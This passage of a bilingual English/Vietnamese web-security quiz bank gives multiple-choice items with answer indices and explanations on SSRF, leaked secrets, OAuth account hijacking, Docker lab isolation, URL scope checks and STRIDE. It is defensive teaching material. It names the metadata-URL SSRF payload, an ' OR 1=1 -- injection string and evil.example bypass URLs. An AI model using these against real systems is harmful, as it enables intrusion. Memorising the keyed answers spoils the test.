              "SSRF merged into A01:2025 Broken Access Control (previously A10:2021; A10:2025 is now Exceptional Conditions); the Vulnerability is unrestricted fetch(req.body.avatarUrl), and the Exploit is sending the 169.254.169.254 URL.|||SSRF đã gộp vào A01:2025 Broken Access Control (trước là A10:2021; A10:2025 thành Xử lý ngoại lệ); Lỗ hổng là fetch(req.body.avatarUrl) không chặn URL/IP, còn Khai thác là hành động gửi URL 169.254.169.254."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is right: OWASP Top 10:2025 merged SSRF (which stood alone as A10:2021) into A01:2025 Broken Access Control, and introduced A10:2025 Mishandling of Exceptional Conditions (plus A03:2025 Software Supply Chain Failures). In standard terminology, the Vulnerability is the flaw in your code/configuration (unrestricted fetch), the Threat is the potential attacker/scenario, the Exploit is the concrete payload/action triggering the flaw (sending the 169.254.169.254 metadata URL), and Risk is likelihood multiplied by impact. To fix SSRF (the core lesson of Capital One 2019), enforce a host allowlist, resolve DNS and block loopback/link-local/private IP ranges (including 169.254.0.0/16), disable automatic redirects, and enforce IMDSv2 on EC2 (hop limit 1). A is the most tempting trap because many older blog posts still quote OWASP Top 10:2021 (A10 SSRF) and A also swaps Vulnerability with Threat/Exploit. B wrongly merges SSRF into Injection and conflates terms. C misuses A03:2025 (which covers dependencies/build pipelines) and confuses Exploit with Risk/impact.|||D đúng: OWASP Top 10:2025 đã gộp SSRF (vốn đứng riêng là A10:2021) vào A01:2025 Broken Access Control, còn A10:2025 là mục mới Mishandling of Exceptional Conditions (bên cạnh A03:2025 Software Supply Chain Failures). Về thuật ngữ chuẩn, Lỗ hổng (Vulnerability) là điểm yếu trong mã/cấu hình (gọi fetch không chặn URL/IP), Mối đe doạ (Threat) là kẻ tấn công/kịch bản nguy hiểm, Khai thác (Exploit) là payload hay hành động cụ thể kích hoạt lỗ hổng (gửi URL metadata 169.254.169.254), còn Rủi ro (Risk) là xác suất × thiệt hại. Để vá SSRF (bài học chính từ sự cố Capital One 2019), cần dùng allowlist host, phân giải DNS rồi chặn dải IP loopback/link-local/private (gồm 169.254.0.0/16), không follow redirect, và bật IMDSv2 trên EC2 (hop limit 1). A là bẫy dễ dính nhất vì nhiều bài blog cũ vẫn trích bản 2021 (A10 SSRF) đồng thời đảo ngược Khai thác với Lỗ hổng/Mối đe doạ. B gộp nhầm SSRF vào Injection và đánh đồng thuật ngữ. C dùng sai A03:2025 (nói về thư viện/chuỗi cung ứng) và nhầm Khai thác với Rủi ro/thiệt hại."
          },
          {
            "question": "Ten minutes before a demo, a teammate realizes they pushed .env (containing DB_PASSWORD and a third-party PAYMENT_API_KEY) to a public GitHub repository, AND they also placed NEXT_PUBLIC_GIPHY_API_KEY in the Next.js frontend. They run \"git rm .env && git commit -m 'remove env' && git push\" and switch the repo to private, saying both issues are solved. What is the right immediate response and architectural fix?|||Mười phút trước buổi demo, đồng đội phát hiện vừa đẩy nhầm tệp .env (chứa DB_PASSWORD và PAYMENT_API_KEY của bên thứ ba) lên kho GitHub công khai, đồng thời còn đặt NEXT_PUBLIC_GIPHY_API_KEY ở frontend Next.js. Bạn ấy chạy \"git rm .env && git commit -m 'remove env' && git push\" rồi đổi kho sang chế độ riêng tư và bảo cả hai lỗi đã xong. Cách phản ứng tức thì và sửa kiến trúc đúng là gì?",
            "options": [
              "Revoke and rotate every exposed key FIRST and check usage logs, then scrub Git history and enable secret scanning; move NEXT_PUBLIC_* third-party keys to server runtime env behind a backend proxy route.|||Thu hồi và xoay mọi khoá bị lộ TRƯỚC TIÊN kèm rà log sử dụng, sau đó mới dọn lịch sử Git và bật quét bí mật; đưa khoá bên thứ ba khỏi NEXT_PUBLIC_* về biến môi trường server phía sau backend proxy.",
              "Making the repository private and running git rm .env prevents anyone from viewing the earlier commit, so rotating keys is unnecessary; for NEXT_PUBLIC_GIPHY_API_KEY, Base64-encode the string in frontend code so DevTools users cannot read it.|||Đổi kho sang riêng tư và chạy git rm .env đã ngăn người ngoài xem lại commit cũ nên không cần xoay khoá; với NEXT_PUBLIC_GIPHY_API_KEY, chỉ cần mã hoá Base64 trong mã frontend để người mở DevTools không đọc được.",
              "Rewrite Git history with git filter-repo and force-push all branches first, and skip rotating DB_PASSWORD or PAYMENT_API_KEY unless GitHub sends you a security email confirming someone cloned the commit.|||Viết lại lịch sử Git bằng git filter-repo rồi force-push toàn bộ nhánh trước, và không cần xoay DB_PASSWORD hay PAYMENT_API_KEY trừ khi GitHub gửi email bảo mật xác nhận có người đã tải commit cũ về.",
              "Keep NEXT_PUBLIC_GIPHY_API_KEY in Next.js because NEXT_PUBLIC_ variables are encrypted inside the production bundle automatically, and simply add .env to .gitignore so past commits stop exposing the file.|||Giữ nguyên NEXT_PUBLIC_GIPHY_API_KEY trong Next.js vì biến NEXT_PUBLIC_ được tự động mã hoá trong gói build production, và chỉ cần thêm .env vào .gitignore để các commit cũ ngừng lộ tệp này."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is right: automated bots continuously monitor public GitHub events and copy exposed credentials almost immediately. Meanwhile, git rm only deletes .env from the newest commit — previous commits still hold the plaintext file in git log -p. Therefore, step #1 is ALWAYS to revoke and rotate every exposed secret and audit usage logs; cleaning Git history and turning on Secret Scanning / Push Protection come right after. Likewise, any NEXT_PUBLIC_* value is baked straight into client JavaScript visible to every browser (a real incident in a student production project); move third-party keys to server runtime env behind a backend proxy route (with auth, rate limiting, and validation). C is the most tempting trap: scrubbing history alone cannot un-copy a secret that bots already grabbed during those 10 public minutes, and GitHub cannot tell you every anonymous scrape. B fails because git rm keeps old commits and Base64 is trivial reversible encoding, not encryption. D is doubly false: NEXT_PUBLIC_ is plaintext in browser bundles and .gitignore never removes already-committed files.|||A đúng: bot tự động quét luồng sự kiện công khai của GitHub và chép khoá bị lộ gần như ngay lập tức. Ngoài ra, git rm chỉ xoá .env ở commit mới nhất — các commit cũ trong git log -p vẫn chứa nguyên văn tệp đó. Vì vậy bước số 1 LUÔN là thu hồi và xoay ngay mọi bí mật bị lộ kèm rà log sử dụng; dọn lịch sử Git và bật Secret Scanning / Push Protection làm ngay sau đó. Tương tự, mọi biến NEXT_PUBLIC_* đều bị nướng thẳng vào mã JavaScript chạy trên trình duyệt ai cũng đọc được (đúng sự cố thật ở một dự án sinh viên); phải đưa khoá bên thứ ba về biến môi trường server phía sau backend proxy (kèm xác thực, giới hạn tần suất và kiểm tham số). C là bẫy dễ chọn nhất: dọn lịch sử Git không lấy lại được bí mật mà bot đã chép trong 10 phút kho để công khai, và GitHub không thể báo mọi lượt quét ẩn danh. B sai vì git rm không xoá lịch sử và Base64 chỉ là mã hoá đảo ngược trong một giây, không phải mã hoá bí mật. D sai cả hai vế: NEXT_PUBLIC_ hiện trần trong bundle trình duyệt và .gitignore không gỡ tệp đã commit trước đó."
          },
          {
            "question": "While reviewing a backend codebase (auth.service.ts and auth.routes.ts), you find two bugs: (1) an attacker can pre-register victim@uni.edu with their own password (emailVerified: false), and later when the real owner signs in via Google OAuth, oauthRegister merges the account, sets emailVerified: true, and KEEPS the old password hash; (2) an internal admin route checks \"if (req.headers['x-internal-token'] === process.env.INTERNAL_TOKEN)\". What are the risks and exact fixes?|||Khi rà soát mã backend (auth.service.ts và auth.routes.ts), bạn phát hiện hai lỗi: (1) kẻ xấu đăng ký trước email victim@uni.edu bằng mật khẩu của hắn (emailVerified: false), sau đó khi chủ thật đăng nhập Google OAuth thì oauthRegister gộp tài khoản, đặt emailVerified: true nhưng GIỮ NGUYÊN mật khẩu cũ; (2) một route quản trị nội bộ kiểm \"if (req.headers['x-internal-token'] === process.env.INTERNAL_TOKEN)\". Đâu là rủi ro và cách vá chuẩn xác cho cả hai?",
            "options": [
              "Because Google OAuth proved the caller owns victim@uni.edu, keeping the pre-existing password hash is safe and convenient; for x-internal-token, using strict === instead of == in JavaScript already prevents timing side-channels.|||Vì Google OAuth đã chứng minh người đăng nhập sở hữu victim@uni.edu nên giữ nguyên mật khẩu có sẵn là an toàn và tiện lợi; còn với x-internal-token, dùng === chặt thay vì == trong JavaScript đã chặn được lỗi kênh thời gian.",
              "Always wipe password to null on every OAuth login even when emailVerified was already true; for x-internal-token, call crypto.timingSafeEqual(Buffer.from(a), Buffer.from(b)) directly without checking byte lengths first so mismatched lengths return false cleanly.|||Luôn xoá password về null ở mọi lần đăng nhập OAuth kể cả khi emailVerified đã là true từ trước; còn với x-internal-token, gọi thẳng crypto.timingSafeEqual(Buffer.from(a), Buffer.from(b)) mà không cần so độ dài byte trước để khi khác độ dài hàm trả về false gọn gàng.",
              "It enables pre-account hijacking — set password: null and revoke all existing sessions/refresh tokens when merging into an unverified account (keep verified accounts intact); hash both sides with SHA-256/HMAC and compare with crypto.timingSafeEqual (or MessageDigest.isEqual).|||Gây chiếm tài khoản trước (pre-account hijacking) — đặt password: null và thu hồi mọi session/refresh token của tài khoản đó khi gộp vào tài khoản chưa xác thực (giữ nguyên tài khoản đã xác thực); băm cả hai vế bằng SHA-256/HMAC rồi so bằng crypto.timingSafeEqual (hoặc MessageDigest.isEqual).",
              "Have the OAuth callback request the user's plaintext password from Google so the server can compare it against the pre-registered hash, and append Date.now() to x-internal-token before comparing with ===.|||Yêu cầu luồng OAuth nhờ Google trả về mật khẩu gốc của người dùng để máy chủ so với bản băm đăng ký trước, và nối thêm Date.now() vào x-internal-token trước khi so bằng ===."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is right: Google OAuth proving email ownership only proves who is logging in NOW — it does not prove that a password or active session previously attached to an unverified account belongs to the real owner. Keeping that password hash lets the attacker log in with their own password right after the victim verifies the account via OAuth (pre-account hijacking — a real flaw caught during code review of a student project before exploitation), and leaving pre-existing sessions/refresh tokens alive lets the attacker stay logged in even after the password is wiped. Always set password: null AND revoke all existing sessions/refresh tokens when merging into an unverified account (leaving already-verified accounts untouched). For secrets, === returns early at the first differing byte (timing side-channel); the canonical fix is hashing both values with SHA-256 (or HMAC) and comparing the two equal-length digests with crypto.timingSafeEqual in Node.js (or MessageDigest.isEqual in Java) — note that simply checking byte lengths early before timingSafeEqual avoids RangeError and protects secret content, but still leaks the secret's length. B is the most tempting trap: wiping password on already-verified accounts locks out legitimate users who use both password and OAuth, AND calling Node's crypto.timingSafeEqual on raw Buffers of unequal length throws a RangeError crash instead of returning false! A misunderstands both OAuth trust and === timing behavior. D is impossible (OAuth never returns Google passwords) and breaks static token matching.|||C đúng: việc Google OAuth xác nhận email chỉ chứng minh người ĐANG đăng nhập sở hữu email — không chứng minh mật khẩu hay phiên đăng nhập gắn sẵn vào tài khoản chưa xác thực trước đó là của họ. Giữ lại mật khẩu cũ khiến kẻ lập tài khoản trước đăng nhập thẳng vào tài khoản nạn nhân ngay sau khi nạn nhân bấm đăng nhập Google (pre-account hijacking — lỗi thật phát hiện khi rà soát mã một dự án sinh viên trước khi bị khai thác), còn không huỷ session/refresh token tạo trước sẽ để hắn giữ nguyên phiên đã đăng nhập dù mật khẩu đã bị xoá. Phải đặt password: null ĐỒNG THỜI revoke mọi session/refresh token của tài khoản đó khi gộp vào tài khoản chưa xác thực (giữ nguyên nếu tài khoản đã xác thực). Với token bí mật, === dừng ngay ở byte khác đầu tiên (rò kênh thời gian); cách chuẩn là băm cả hai vế bằng SHA-256 (hoặc HMAC) rồi đối chiếu hai digest cùng độ dài bằng crypto.timingSafeEqual trên Node.js (hoặc MessageDigest.isEqual bên Java) — lưu ý nếu chỉ so độ dài byte sớm trước timingSafeEqual thì tránh được RangeError và không lộ nội dung, nhưng vẫn làm lộ độ dài secret. B là bẫy dễ dính nhất: xoá mật khẩu ở tài khoản đã xác thực làm hỏng trải nghiệm người dùng thật, VÀ gọi crypto.timingSafeEqual trực tiếp lên hai Buffer thô khác độ dài sẽ ném lỗi RangeError làm văng request chứ không trả false! A hiểu sai cả ranh giới tin cậy OAuth lẫn cơ chế dừng sớm của ===. D bất khả thi (Google OAuth không bao giờ trả mật khẩu) và làm hỏng đối chiếu token tĩnh."
          },
          {
            "question": "A classmate wants to practice OWASP Juice Shop on a Linux machine / VPS and runs: \"docker run -d -p 3000:3000 -v /var/run/docker.sock:/var/run/docker.sock --privileged bkimminich/juice-shop\". They say: \"Relax, I already ran sudo ufw deny 3000 so nobody on the Wi-Fi or internet can reach it.\" Why is this dangerously broken, and how should you run Juice Shop safely?|||Một bạn cùng lớp muốn luyện OWASP Juice Shop trên máy Linux / VPS nên chạy: \"docker run -d -p 3000:3000 -v /var/run/docker.sock:/var/run/docker.sock --privileged bkimminich/juice-shop\". Bạn ấy bảo: \"Yên tâm, mình đã chạy sudo ufw deny 3000 rồi nên ngoài Wi-Fi hay internet không ai vào được đâu.\" Cấu hình này sai nguy hiểm ở đâu và chạy Juice Shop an toàn thế nào?",
            "options": [
              "Running sudo ufw deny 3000 already blocks external connections to -p 3000:3000 on Linux; the only mistake is detached mode (-d) without a restart limit, so removing -d makes Juice Shop safe to host on a public VPS.|||Chạy sudo ufw deny 3000 đã chặn hoàn toàn truy cập từ bên ngoài vào -p 3000:3000 trên Linux; lỗi duy nhất là dùng cờ -d (chạy nền) thiếu giới hạn khởi động lại, nên bỏ -d là chạy Juice Shop trên VPS công cộng an toàn.",
              "-p 3000:3000 binds 0.0.0.0 and published-port traffic takes FORWARD (never hitting INPUT, so ufw deny never touches it; use DOCKER-USER or 127.0.0.1), while --privileged + docker.sock allow host takeover; run locally with -p 127.0.0.1:3000:3000 --rm --cap-drop=ALL --security-opt=no-new-privileges --memory=512m --pids-limit=256.|||-p 3000:3000 mở 0.0.0.0 và traffic tới cổng publish đi đường FORWARD (không qua INPUT nên ufw deny không chạm tới; cần DOCKER-USER hoặc bind 127.0.0.1), còn --privileged + docker.sock cho phép chiếm máy chủ; chỉ chạy cục bộ với -p 127.0.0.1:3000:3000 --rm --cap-drop=ALL --security-opt=no-new-privileges --memory=512m --pids-limit=256.",
              "Mounting /var/run/docker.sock is required so OWASP Juice Shop can reset its SQLite challenges between sessions; simply drop --privileged and keep -p 3000:3000 on your public VPS as long as SSH uses key-based login.|||Gắn /var/run/docker.sock là bắt buộc để OWASP Juice Shop đặt lại các thử thách SQLite giữa các buổi học; chỉ cần bỏ --privileged và giữ nguyên -p 3000:3000 trên VPS công cộng miễn SSH đã đăng nhập bằng khoá.",
              "Because Docker containers are full virtual machines with isolated guest kernels, --privileged cannot affect the host Linux OS; you only need to add --memory=512m and --pids-limit=256 so Juice Shop cannot freeze your laptop.|||Vì container Docker là máy ảo hoàn chỉnh có nhân hệ điều hành tách biệt hoàn toàn nên --privileged không thể chạm vào máy chủ Linux; bạn chỉ cần thêm --memory=512m và --pids-limit=256 để Juice Shop không làm treo laptop."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is right: omitting the host IP in -p 3000:3000 publishes the intentionally vulnerable app on 0.0.0.0 (every network interface), and on Linux traffic to a published port is DNAT'd at PREROUTING and routed through the FORWARD chain (DOCKER-USER → DOCKER) — it never passes through INPUT, so ufw deny 3000 never touches it; to block outside access you must add rules in DOCKER-USER or bind 127.0.0.1! Worse, combining a deliberately vulnerable app with --privileged and /var/run/docker.sock lets any exploit spawn a root container mounting the host filesystem (yielding the same consequence: full control over the Docker daemon, just like the exposed TCP Docker APIs on port 2375 exploited by Kinsing/TeamTNT). Never deploy Juice Shop on a public VPS: run it locally bound to 127.0.0.1:3000:3000 with --rm, --cap-drop=ALL, --security-opt=no-new-privileges, --memory=512m, --pids-limit=256, and zero host mounts. A is the most tempting trap because developers expect UFW's INPUT rules to block every published port by default. C is false: Juice Shop never needs docker.sock, and an SSH key does nothing to protect an exposed port 3000. D confuses containers (which share the host OS kernel) with VMs (isolated via a hypervisor and separate guest kernel).|||B đúng: viết -p 3000:3000 không ghi IP máy chủ sẽ mở ứng dụng cố ý có lỗ ra 0.0.0.0 (mọi card mạng), và trên Linux traffic tới cổng publish bị DNAT ở PREROUTING rồi đi đường FORWARD (DOCKER-USER → DOCKER), không bao giờ qua chuỗi INPUT nên ufw deny 3000 không chạm tới; muốn chặn phải đặt luật ở chuỗi DOCKER-USER hoặc bind 127.0.0.1! Nguy hiểm hơn, ghép ứng dụng cố ý có lỗ với --privileged và /var/run/docker.sock cho phép kẻ khai thác tạo container root gắn toàn bộ ổ đĩa máy thật (hậu quả tương tự: toàn quyền Docker daemon, giống Docker API hở qua TCP cổng 2375 mà Kinsing/TeamTNT khai thác). Tuyệt đối không dựng Juice Shop lên VPS công cộng: chỉ chạy cục bộ với 127.0.0.1:3000:3000, --rm, --cap-drop=ALL, --security-opt=no-new-privileges, --memory=512m, --pids-limit=256 và không gắn thư mục máy thật. A là bẫy dễ dính nhất vì nhiều người mặc định tưởng luật INPUT của UFW chặn được mọi cổng Docker mở ra. C sai: Juice Shop không bao giờ cần docker.sock, và khoá SSH không bảo vệ được cổng 3000 đang mở toang. D nhầm container (dùng chung nhân hệ điều hành với máy chủ) với máy ảo VM (tách biệt qua hypervisor và nhân riêng)."
          },
          {
            "question": "You write a local Node.js scope guard so your security test script only hits your own lab: \"function assertInLabScope(u) { if (!u.startsWith('http://127.0.0.1')) throw new Error('Out of scope'); }\". Meanwhile, a classmate asks whether it is fine to run the script against the university's real student portal \"just to see if ' OR 1=1 -- triggers an error, without downloading any data.\" Which answer accurately diagnoses BOTH the code bug and the ethics rule?|||Bạn viết hàm gác phạm vi bằng Node.js để script test bảo mật chỉ gửi request tới phòng lab của mình: \"function assertInLabScope(u) { if (!u.startsWith('http://127.0.0.1')) throw new Error('Out of scope'); }\". Trong lúc đó, bạn cùng lớp hỏi liệu có ổn không nếu trỏ script vào cổng sinh viên thật của trường \"chỉ để xem ' OR 1=1 -- có báo lỗi không thôi, không hề tải dữ liệu về.\" Đáp án nào chẩn đoán ĐÚNG cả lỗi mã lẫn luật đạo đức?",
            "options": [
              "startsWith is bypassed by http://127.0.0.1.evil.example/ or http://127.0.0.1@evil.example/; parse via new URL() (protocol, no userinfo, exact loopback hostname, lab port allowlist) — and probing any live site without written permission is unauthorized even without taking data.|||startsWith bị vượt qua bởi http://127.0.0.1.evil.example/ hay http://127.0.0.1@evil.example/; phân tích bằng new URL() (protocol, cấm userinfo, khớp hostname loopback, danh sách trắng cổng) — và thử payload lên web thật không có uỷ quyền bằng văn bản đều trái phép dù không lấy dữ liệu.",
              "Adding && !u.includes('edu') alongside u.startsWith('http://127.0.0.1') closes all URL bypasses cleanly; ethically, sending ' OR 1=1 -- to the school portal is acceptable as long as you do not download any database rows and email IT support afterward.|||Thêm && !u.includes('edu') cùng với u.startsWith('http://127.0.0.1') sẽ chặn kín mọi đường vượt qua URL; về đạo đức, gửi ' OR 1=1 -- lên cổng trường được chấp nhận miễn bạn không tải bản ghi nào và định gửi email báo lại bộ phận IT sau đó.",
              "u.startsWith('http://127.0.0.1') is already safe because DNS forbids domain labels starting with digits; if running a Spring Boot lab, you should also set management.endpoints.web.exposure.include=* so Actuator logs and audits every test request automatically.|||u.startsWith('http://127.0.0.1') vốn đã an toàn vì DNS cấm tên miền bắt đầu bằng chữ số; nếu chạy phòng lab Spring Boot, bạn nên đặt thêm management.endpoints.web.exposure.include=* để Actuator tự động ghi log và kiểm toán mọi request thử nghiệm.",
              "Replace startsWith with u.includes('localhost') || u.includes('127.0.0.1') so IPv6 and named local hosts work without extra parsing; legally, read-only vulnerability probing without extracting files is permitted on public university portals.|||Đổi startsWith thành u.includes('localhost') || u.includes('127.0.0.1') để hỗ trợ cả IPv6 và localhost mà không cần phân tích thêm; về mặt pháp lý, dò lỗ hổng chỉ-đọc không trích xuất tệp được phép chạy trên cổng đại học công khai."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is right: string prefix checks like startsWith('http://127.0.0.1') do not parse URL authority structure — both http://127.0.0.1.evil.example:3000/ (subdomain starting with 127.0.0.1) and http://127.0.0.1@evil.example/ (userinfo before @) pass startsWith while sending traffic to evil.example! Always parse with new URL(), allow only http:/https:, reject username/password, exact-match loopback hostname (127.0.0.1, localhost, [::1]), and allowlist lab ports. Ethically and legally, sending exploit payloads to ANY system you do not own and lack written authorization for is unauthorized regardless of intent or whether data was taken — stick strictly to your own 127.0.0.1 lab, authorized training platforms (e.g., PortSwigger Web Security Academy), or formal written scope. D is the most tempting trap because includes() looks flexible, yet https://evil.example/?q=localhost bypasses it immediately AND \"read-only\" probing without permission is still illegal. B relies on a broken denylist and repeats the \"good intentions excuse\". C is doubly wrong: DNS allows digit-leading labels, and exposing all Spring Boot Actuator endpoints (*) leaks sensitive runtime config/env data.|||A đúng: kiểm tiền tố chuỗi như startsWith('http://127.0.0.1') không phân tích cấu trúc tên miền của URL — cả http://127.0.0.1.evil.example:3000/ (tên miền phụ bắt đầu bằng 127.0.0.1) lẫn http://127.0.0.1@evil.example/ (phần userinfo trước dấu @) đều lọt qua startsWith nhưng lại gửi request sang evil.example! Luôn phân tích bằng new URL(), chỉ nhận http:/https:, cấm username/password, khớp chính xác hostname loopback (127.0.0.1, localhost, [::1]) và danh sách trắng cổng lab. Về đạo đức và pháp lý, gửi payload khai thác tới BẤT KỲ hệ thống nào bạn không sở hữu và không có văn bản uỷ quyền đều là trái phép bất kể ý định hay có lấy dữ liệu hay không — chỉ thực hành trên 127.0.0.1 của mình, nền tảng học hợp pháp (như PortSwigger Web Security Academy) hoặc phạm vi uỷ quyền rõ ràng. D là bẫy dễ chọn nhất vì includes() nhìn linh hoạt nhưng https://evil.example/?q=localhost vượt qua ngay tức khắc VÀ dò \"chỉ-đọc\" không xin phép vẫn là trái phép. B dựa vào danh sách đen hở và mắc bẫy \"ý định tốt\". C sai cả hai vế: DNS cho phép nhãn tên miền bắt đầu bằng số, và mở management.endpoints.web.exposure.include=* trên Spring Boot làm lộ hàng loạt endpoint Actuator nhạy cảm."
          },
          {
            "question": "During a 20-minute threat-modelling session for LabFlow (using Adam Shostack's 4 questions before coding), your team spots three gaps across the browser-to-API trust boundary: (1) DELETE /api/bookings/:id trusts a plain x-user-id header instead of verifying a signed session token; (2) POST /api/bookings/:id/approve lets a regular STUDENT approve bookings because there is no server-side role check; (3) when an admin cancels a booking, nothing is written to audit_logs showing who cancelled what and when. Which STRIDE mapping and OWASP Top 10:2025 category are accurate?|||Trong buổi mô hình hoá mối đe doạ 20 phút cho LabFlow (theo 4 câu hỏi của Adam Shostack trước khi code), nhóm bạn phát hiện 3 lỗ hổng thiết kế tại ranh giới tin cậy giữa trình duyệt và API: (1) DELETE /api/bookings/:id tin thẳng header x-user-id trần thay vì xác minh token có chữ ký; (2) POST /api/bookings/:id/approve cho sinh viên thường duyệt lịch vì thiếu kiểm vai trò ở server; (3) khi admin huỷ lịch, không có gì ghi vào audit_logs cho biết ai huỷ lịch nào lúc nào. Cách ánh xạ STRIDE và mục OWASP Top 10:2025 nào chính xác?",
            "options": [
              "(1) Tampering (T), (2) Information Disclosure (I), (3) Denial of Service (D); threat modelling primarily targets A04:2025 Cryptographic Failures once the application has already been deployed to production.|||(1) Tampering (T — Can thiệp), (2) Information Disclosure (I — Lộ thông tin), (3) Denial of Service (D — Từ chối dịch vụ); mô hình hoá mối đe doạ chủ yếu nhắm tới A04:2025 Cryptographic Failures sau khi ứng dụng đã triển khai lên production.",
              "(1) Elevation of Privilege (E), (2) Spoofing (S), (3) Tampering (T); completing a STRIDE table before sprint 1 replaces unit tests and code review so your CI pipeline only needs automated SAST (Static Application Security Testing — static code analysis) scanners.|||(1) Elevation of Privilege (E — Leo thang đặc quyền), (2) Spoofing (S — Giả mạo), (3) Tampering (T — Can thiệp); hoàn thành bảng STRIDE trước sprint 1 sẽ thay thế được unit test và code review nên CI chỉ cần chạy máy quét SAST (quét mã tĩnh).",
              "(1) Spoofing (S — faking identity), (2) Elevation of Privilege (E — unauthorized admin action), (3) Repudiation (R — untraceable actions with no audit log); doing this before coding directly targets A06:2025 Insecure Design (previously A04:2021).|||(1) Spoofing (S — Giả mạo danh tính), (2) Elevation of Privilege (E — Leo thang quyền admin), (3) Repudiation (R — Chối bỏ vì thiếu audit log); làm trước khi code đánh thẳng vào A06:2025 Insecure Design (trước là A04:2021).",
              "(1) Repudiation (R), (2) Denial of Service (D), (3) Information Disclosure (I); STRIDE applies strictly to cloud network firewalls and does not map to Express or Spring Boot application routes or business logic.|||(1) Repudiation (R — Chối bỏ), (2) Denial of Service (D — Từ chối dịch vụ), (3) Information Disclosure (I — Lộ thông tin); STRIDE chỉ áp dụng cho tường lửa mạng đám mây chứ không ánh xạ vào route hay nghiệp vụ Express/Spring Boot."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is right: (1) sending a forged plain x-user-id header pretends to be another user — that is Spoofing (S); (2) a normal STUDENT executing an ADMIN-only approval crosses a privilege boundary — that is Elevation of Privilege (E); (3) missing audit_logs means someone can cancel bookings and credibly deny doing it — that is Repudiation (R). Running a 20-minute threat model before coding catches missing architectural controls that automated scanners rarely spot, directly addressing A06:2025 Insecure Design (previously A04:2021). B is the most tempting trap because beginners frequently swap Spoofing (faking WHO you are) with Elevation of Privilege (doing MORE than your role allows), and mistakenly think threat modelling replaces regression tests (step 4 of Shostack's questions — 'Did we do a good enough job?' — requires verifying controls with tests). A and D misalign all three STRIDE letters and misunderstand when/where threat modelling applies.|||C đúng: (1) tự bịa header x-user-id trần để đóng giả người khác chính là Spoofing (S — Giả mạo); (2) một STUDENT thực hiện được hành động duyệt lịch chỉ dành cho ADMIN là vượt bậc quyền — Elevation of Privilege (E — Leo thang đặc quyền); (3) thiếu audit_logs khiến người thực hiện có thể chối phăng không truy vết được — Repudiation (R — Chối bỏ). Làm mô hình hoá 20 phút trước khi viết code tóm gọn những chốt chặn kiến trúc bị thiếu mà máy quét tự động hiếm khi thấy, đánh thẳng vào A06:2025 Insecure Design (trước là A04:2021). B là bẫy dễ nhầm nhất vì người mới rất hay đảo Spoofing (giả làm AI) với Elevation of Privilege (làm VƯỢT quyền vai trò), lại tưởng bảng STRIDE thay được test hồi quy (câu hỏi số 4 của Shostack — 'Đã làm đủ tốt chưa?' — đòi hỏi khoá chốt chặn bằng test). A và D ghép lệch cả 3 chữ STRIDE và hiểu sai thời điểm, phạm vi áp dụng."
          },
          {
            "question": "Your team wrote a threat model in Week 1 and archived it as a PDF. In Sprint 4, a teammate ships two changes without updating the threat model: (a) POST /api/uploads/presign issues a presigned upload URL (a pre-signed URL letting clients upload directly to the storage bucket) signing any client-declared Content-Type (allowing HTML/SVG into the shared media bucket) and /complete accepts any storage key without verifying ownership; (b) POST /api/bookings adds rate limiting keyed on the client-supplied x-client-ip header to block Denial of Service (D). Drawing on Chapter 0 (including Facebook \"View As\" 2018 and real student-project findings), what are the core flaws here?|||Nhóm bạn làm bản mô hình hoá mối đe doạ ở Tuần 1 rồi cất vào tệp PDF. Sang Sprint 4, đồng đội thêm hai thay đổi mà không cập nhật lại bản mô hình: (a) POST /api/uploads/presign cấp presigned upload (URL ký sẵn để upload thẳng lên bucket) ký nguyên Content-Type do client khai (cho phép đưa HTML/SVG vào chung bucket media) và tuyến /complete nhận bất kỳ key lưu trữ nào không kiểm chủ sở hữu; (b) POST /api/bookings thêm rate limit tính theo header x-client-ip do client gửi để chống Từ chối dịch vụ (D). Dựa trên Chương 0 (gồm sự cố Facebook \"View As\" 2018 và bài học dự án sinh viên thật), đâu là các lỗi cốt lõi ở đây?",
            "options": [
              "Once Week 1's threat model is signed off and CI linters pass, Sprint 4 routes need no fresh design review; keying rate limits on x-client-ip is reliable because standard HTTP clients always report their true network IP accurately.|||Một khi bản mô hình Tuần 1 đã chốt và linter trong CI chạy xanh thì các route ở Sprint 4 không cần rà thiết kế lại; tính rate limit theo x-client-ip là đáng tin cậy vì mọi HTTP client chuẩn đều gửi đúng địa chỉ IP mạng thật của mình.",
              "Only the rate limiter needs tweaking by hashing x-client-ip with MD5 before counting requests; signing client-declared Content-Type on a presigned upload URL is safe because object storage buckets only store raw bytes and never return headers to browsers.|||Chỉ bộ giới hạn tần suất cần chỉnh bằng cách băm x-client-ip với MD5 trước khi đếm request; ký nguyên Content-Type do client khai trên URL tải lên ký sẵn là an toàn vì kho lưu trữ đối tượng chỉ giữ byte thô chứ không bao giờ trả header cho trình duyệt.",
              "Both flaws can be fixed cleanly on the frontend by adding accept=\".png,.jpg\" to the file input and a 2-second setTimeout cooldown on the Submit button, without changing server code or updating the Week 1 threat model PDF.|||Cả hai lỗi đều sửa gọn ở frontend bằng cách thêm accept=\".png,.jpg\" vào thẻ chọn tệp và đặt setTimeout khoá nút Gửi 2 giây, không cần động vào code server hay cập nhật lại tệp PDF mô hình hoá mối đe doạ của Tuần 1.",
              "Update the threat model whenever new endpoints or cross-feature flows cross trust boundaries (like Facebook \"View As\" 2018); enforce safe Content-Type and key-ownership on every upload path, and key rate limits by verified actor.userId instead of spoofable x-client-ip.|||Phải cập nhật threat model mỗi khi thêm endpoint hay điểm giao tính năng qua ranh giới tin cậy (như Facebook \"View As\" 2018); ép Content-Type an toàn và kiểm chủ key ở mọi đường tải lên, đồng thời tính rate limit theo actor.userId đã xác thực thay vì x-client-ip dễ giả mạo."
            ],
            "correctIndex": 3,
            "points": 1,
